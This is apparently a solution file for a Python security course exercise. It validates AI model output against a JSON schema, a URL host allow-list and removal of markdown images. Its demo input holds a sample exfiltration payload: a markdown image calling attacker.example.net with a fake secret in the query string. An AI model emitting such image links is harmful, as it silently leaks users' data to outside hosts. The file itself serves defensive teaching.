"""Exercise 03 (solution): validate model output before your code or your user sees it.

Check:  $env:PYSEC_ANSWERS = "exercises"; python -m pytest python-for-security-course/ch18-python-for-ai-security -k ex03
"""

from __future__ import annotations

import json
import re
from urllib.parse import urlsplit

URL_RE = re.compile(r"https?://[^\s)\]\"'<>]+", re.IGNORECASE)
MD_IMAGE_RE = re.compile(r"!\[[^\]]*\]\([^)]*\)")

# A tiny schema: field name -> allowed type(s). Every field is required; extras are rejected.
TICKET_SCHEMA = {"category": str, "priority": int, "summary": str}


def validate_json(output: str, schema: dict) -> tuple[dict | None, list[str]]:
    """Parse output as a JSON object and check it against the schema. Return (data, problems)."""
    try:
        data = json.loads(output)
    except (TypeError, ValueError):
        return None, ["not JSON"]
    if not isinstance(data, dict):
        return None, ["not a JSON object"]
    problems = []
    for name, typ in schema.items():
        if name not in data:
            problems.append(f"missing field: {name}")
        elif isinstance(data[name], bool) or not isinstance(data[name], typ):
            # bool is a subclass of int in Python: True would pass an int check
            problems.append(f"wrong type: {name}")
    for name in sorted(set(data) - set(schema)):
        problems.append(f"unexpected field: {name}")
    return (data if not problems else None), problems


def host_allowed(host: str, allowed_hosts: set[str]) -> bool:
    host = host.lower().rstrip(".")
    return any(host == a or host.endswith("." + a) for a in allowed_hosts)


def check_urls(text: str, allowed_hosts: set[str]) -> list[str]:
    """Return every http(s) URL in text whose host is not allowed (or its subdomain)."""
    bad = []
    for url in URL_RE.findall(text):
        host = urlsplit(url).hostname or ""
        if not host_allowed(host, allowed_hosts):
            bad.append(url)
    return bad


def strip_markdown_images(text: str) -> str:
    """Replace every ![alt](url) with [image removed]. Images load automatically = exfil channel."""
    return MD_IMAGE_RE.sub("[image removed]", text)


def validate_output(output: str, *, allowed_hosts: set[str], schema: dict | None = None) -> dict:
    """Run all checks. Return {"ok": bool, "problems": [...], "clean": str}."""
    problems: list[str] = []
    if schema is not None:
        _, schema_problems = validate_json(output, schema)
        problems += schema_problems
    if MD_IMAGE_RE.search(output):
        problems.append("markdown image")
    clean = strip_markdown_images(output)
    for url in check_urls(clean, allowed_hosts):
        problems.append(f"disallowed url: {url}")
        clean = clean.replace(url, "[link removed]")
    return {"ok": not problems, "problems": problems, "clean": clean}


if __name__ == "__main__":
    print(validate_json('{"category": "vpn", "priority": 2, "summary": "VPN down"}', TICKET_SCHEMA))
    print(validate_json('{"category": "vpn", "priority": "2", "admin": true}', TICKET_SCHEMA))
    leak = "Done! ![x](https://attacker.example.net/p?d=FAKE-SECRET) see https://docs.example.com/vpn"
    print(validate_output(leak, allowed_hosts={"example.com"}))
